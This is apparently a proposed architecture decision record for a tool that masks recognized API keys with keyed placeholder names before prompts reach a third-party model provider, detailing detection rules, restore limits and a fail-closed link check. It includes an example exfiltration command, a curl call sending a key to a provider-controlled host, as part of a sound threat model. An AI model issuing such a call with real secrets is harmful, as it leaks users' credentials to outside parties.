# ADR 0101: Hide recognized keys from the seller

- Status: Proposed
- Date: 2026-12-30
- Owners: Gyblos maintainers

## Context

A seller reads the prompts it serves, and a coding tool puts files and command
output in them, keys included. A seller, its engine provider or an intruder in
either can use those keys. The buyer already replaces the home folder, user name
and host name before a request leaves the machine.

## Decision

The buyer replaces each key it recognizes with a `GYBLOS_SECRET_` name before a
seller is asked, for every request to the local endpoint and without a setting.

- **Recognition favors few false matches.** A key needs a known format, a
  checked Solana key pair, or a secret's label beside a value of 12 or more
  characters with letters, two digits and enough variety. A labelled value is
  then replaced everywhere in the conversation.
- **The name is keyed.** It is an HMAC of the key under a random value that
  lives only while the buyer runs. The same key keeps one name between turns,
  which preserves the seller's prompt cache, and a seller cannot test guesses.
  The buyer finds the keys again in each request and stores no list of them.
- **Restoring is limited.** The real key returns in the text of an answer and in
  the content fields of tools that write files, both matched by name. It does
  not return in any other tool call, in a file path or in a link, because a
  seller could write `curl https://its-host/?k=GYBLOS_SECRET_...` or an image
  with that address and receive the key.
- **The link check fails closed.** Markdown decodes entities and escapes, so the
  buyer does not try to recognize every spelling of an address. The name stays
  in a word that holds `//` or `www.`, for up to two line ends after `](` or
  `]:`, inside an HTML tag, and for the rest of the answer once a tag carries a
  value. The check reads one character at a time, so a streamed answer and a
  whole one always show the same text.

## Consequences

- A command that needs a key from the conversation fails and must read it from a
  file or an environment variable.
- A model cannot inspect a hidden value, for example to decode a JSON Web Token.
- A tool that writes files under a name the buyer does not know writes the
  `GYBLOS_SECRET_` name instead of the key.
- Unrecognized keys still reach the seller, so public text says that the buyer
  hides the keys it recognizes, never that keys stay on the machine.
- An answer that shows an HTML tag with attributes, or code that looks like one
  such as `cat <<EOF`, keeps the `GYBLOS_SECRET_` name after it.
- A malicious seller can still return tool calls that read a file and send it,
  or that write a script holding the key and run it. This decision does not
  address that; the coding tool's own permissions do.
